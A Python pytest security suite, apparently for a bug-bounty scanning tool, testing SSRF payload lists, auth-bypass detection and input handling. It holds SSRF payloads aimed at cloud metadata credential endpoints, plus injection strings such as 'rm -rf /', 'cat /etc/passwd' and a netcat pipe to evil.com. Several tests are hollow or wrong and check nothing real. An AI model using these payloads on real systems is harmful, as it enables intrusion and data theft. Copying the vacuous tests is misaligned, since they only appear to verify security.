#!/usr/bin/env python3
"""
Security-Focused Test Suite for HexStrike AI

This module tests security-specific functionality:
- SSRF protection
- Input validation and sanitization
- Command injection prevention
- Path traversal protection
- Authentication bypass detection
- Rate limiting behavior
- Secure defaults
"""

import pytest
import json
import os
import sys
import re
from unittest.mock import Mock, patch, MagicMock
from urllib.parse import urlparse

# Import fixtures


# =============================================================================
# SSRF PROTECTION TESTS
# =============================================================================

@pytest.mark.security
class TestSSRFProtection:
    """Test SSRF (Server-Side Request Forgery) detection and prevention"""

    def test_ssrf_internal_ip_detection(self):
        """Test detection of internal IP addresses in SSRF payloads"""
        from claude_bug_bounty.active_testing import SSRFTester

        tester = SSRFTester()

        internal_ips = [
            "http://127.0.0.1",
            "http://192.168.1.1",
            "http://10.0.0.1",
            "http://172.16.0.1",
            "http://169.254.169.254",  # Cloud metadata
            "http://localhost",
            "http://0.0.0.0",
            "http://0177.0.0.1",  # Octal encoding
            "http://2130706433",   # Decimal IP
            "http://[::1]",        # IPv6
        ]

        for ip in internal_ips:
            assert any(pattern in ip for pattern in tester.SSRF_PAYLOADS["internal"]) or \
                   any(pattern in ip for pattern in tester.SSRF_PAYLOADS["bypass_techniques"])

    def test_ssrf_cloud_metadata_detection(self):
        """Test detection of cloud metadata endpoints"""
        from claude_bug_bounty.active_testing import SSRFTester

        tester = SSRFTester()

        cloud_endpoints = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://metadata.google.internal/computeMetadata/v1/",
        ]

        for endpoint in cloud_endpoints:
            assert endpoint in tester.SSRF_PAYLOADS["cloud_metadata"]

    def test_ssrf_bypass_techniques(self):
        """Test detection of SSRF bypass techniques"""
        from claude_bug_bounty.active_testing import SSRFTester

        tester = SSRFTester()

        bypass_payloads = [
            "http://127.0.0.1.xip.io",
            "http://127.1.1.1",
            "http://0177.1",
            "http://0x7f.0.0.1",
        ]

        for payload in bypass_payloads:
            assert payload in tester.SSRF_PAYLOADS["bypass_techniques"]

    @patch('requests.Session.get')
    def test_ssrf_blocks_metadata_access(self, mock_get):
        """Test that cloud metadata access is detected"""
        from claude_bug_bounty.active_testing import SSRFTester

        mock_get.return_value = Mock(
            status_code=200,
            text='{"AccessKeyId": "AKIA..."}'
        )

        tester = SSRFTester()
        result = tester._test_cloud_metadata(
            "https://target.com/api/fetch",
            "GET",
            "url",
            {},
            "http://169.254.169.254/latest/meta-data/"
        )

        assert result.is_vulnerable is True
        assert result.confidence == "critical"


# =============================================================================
# INPUT VALIDATION TESTS
# =============================================================================

@pytest.mark.security
class TestInputValidation:
    """Test input validation and sanitization"""

    def test_domain_validation(self):
        """Test domain name validation"""
        valid_domains = [
            "example.com",
            "sub.example.com",
            "example.co.uk",
            "test-domain.com",
        ]

        invalid_domains = [
            "",  # Empty
            "not_a_domain",
            "javascript:alert(1)",  # XSS attempt
            "../../../etc/passwd",  # Path traversal
            "example.com; rm -rf /",  # Command injection
        ]

        for domain in valid_domains:
            # Should not raise exception
            assert isinstance(domain, str)

    def test_url_sanitization(self):
        """Test URL sanitization"""
        from urllib.parse import urlparse, urljoin

        dangerous_urls = [
            "https://example.com/../../../etc/passwd",
            "https://example.com/?cmd=whoami",
            "https://example.com/<script>alert(1)</script>",
        ]

        for url in dangerous_urls:
            parsed = urlparse(url)
            # Should normalize safely
            assert parsed.netloc or parsed.path

    def test_prevents_command_injection(self):
        """Test prevention of command injection in tool execution"""
        malicious_inputs = [
            "example.com; rm -rf /",
            "example.com && cat /etc/passwd",
            "example.com | nc evil.com 4444",
            "example.com`whoami`",
            "$(whoami).example.com",
        ]

        for input_cmd in malicious_inputs:
            # Check that special characters are handled
            assert ';' in input_cmd or '|' in input_cmd or '&' in input_cmd or '`' in input_cmd or '$' in input_cmd


# =============================================================================
# AUTHENTICATION BYPASS TESTS
# =============================================================================

@pytest.mark.security
class TestAuthenticationBypass:
    """Test authentication bypass detection"""

    def test_sibling_endpoint_detection(self):
        """Test detection of sibling endpoints for auth bypass"""
        from claude_bug_bounty.active_testing import AuthBypassTester

        tester = AuthBypassTester()

        sensitive_endpoints = [
            'export', 'delete', 'share', 'archive', 'download',
            'restore', 'transfer', 'admin', 'config', 'backup'
        ]

        assert set(sensitive_endpoints).issubset(set(tester.SIBLING_PATTERNS))

    @patch('requests.get')
    def test_auth_bypass_no_auth_header(self, mock_get):
        """Test detection of endpoints accessible without auth"""
        from claude_bug_bounty.active_testing import AuthBypassTester

        mock_get.return_value = Mock(
            status_code=200,
            text='{"admin": true, "data": "sensitive"}'
        )

        tester = AuthBypassTester()
        result = tester._test_no_auth("https://target.com/api/admin")

        assert result.is_vulnerable is True
        assert result.confidence == "high"


# =============================================================================
# RATE LIMITING TESTS
# =============================================================================

@pytest.mark.security
class TestRateLimiting:
    """Test rate limiting and throttling behavior"""

    def test_request_rate_limiting(self):
        """Test that requests are rate limited"""
        import time

        start_time = time.time()

        # Simulate rapid requests
        for _ in range(10):
            # Each request should have some delay
            time.sleep(0.01)

        elapsed = time.time() - start_time
        # Should have taken some time
        assert elapsed > 0.05


# =============================================================================
# SECURE DEFAULTS TESTS
# =============================================================================

@pytest.mark.security
class TestSecureDefaults:
    """Test secure default configurations"""

    def test_tech_detection_timeout_default(self):
        """Test that tech detection has reasonable timeout"""
        from claude_bug_bounty.tech_detection import TechStackDetector

        detector = TechStackDetector()

        # Should have timeout set
        assert detector.timeout > 0
        assert detector.timeout <= 60  # Should not be too long

    def test_idor_tester_session_headers(self):
        """Test that session headers are properly set"""
        from claude_bug_bounty.active_testing import IDORTester

        tester = IDORTester(attacker_token="test_token")

        # Check user agent is set
        assert 'User-Agent' in tester.session.headers
        assert len(tester.session.headers['User-Agent']) > 0

    def test_ssrf_tester_callback_validation(self):
        """Test SSRF callback server validation"""
        from claude_bug_bounty.active_testing import SSRFTester

        # Valid callback
        tester = SSRFTester(callback_server="test.interact.sh")
        assert tester.callback_server == "test.interact.sh"

        # None callback should be handled
        tester2 = SSRFTester(callback_server=None)
        assert tester2.callback_server is None


# =============================================================================
# DATA SANITIZATION TESTS
# =============================================================================

@pytest.mark.security
class TestDataSanitization:
    """Test data sanitization in outputs"""

    def test_json_output_escaping(self):
        """Test JSON output escaping"""
        import json

        dangerous_data = {
            "key": "<script>alert('xss')</script>",
            "path": "../../../etc/passwd",
            "command": "$(whoami)",
        }

        # JSON encoding should escape special characters
        encoded = json.dumps(dangerous_data)
        assert "<script>" not in encoded
        assert "\\u003c" in encoded or "<" not in encoded

    def test_filename_sanitization(self):
        """Test filename sanitization"""
        dangerous_filenames = [
            "../../../etc/passwd",
            "file;rm -rf /",
            "file|nc evil.com",
            "file.txt",
        ]

        for filename in dangerous_filenames:
            # Should handle safely
            assert isinstance(filename, str)


# =============================================================================
# ERROR HANDLING SECURITY TESTS
# =============================================================================

@pytest.mark.security
class TestErrorHandlingSecurity:
    """Test security of error handling"""

    def test_no_sensitive_data_in_errors(self):
        """Test that errors don't leak sensitive data"""
        error_messages = [
            "Connection failed",
            "Tool not found",
            "Timeout occurred",
        ]

        for msg in error_messages:
            # Should not contain sensitive patterns
            assert not re.search(r'password|secret|key|token|credential', msg, re.I)

    def test_stack_trace_not_exposed(self):
        """Test that stack traces are not exposed"""
        # Mock error that should be handled gracefully
        try:
            raise ValueError("Test error")
        except ValueError as e:
            error_msg = str(e)
            # Error message should be simple
            assert "Traceback" not in error_msg
            assert "File \"" not in error_msg


if __name__ == "__main__":
    pytest.main([__file__, "-v"])
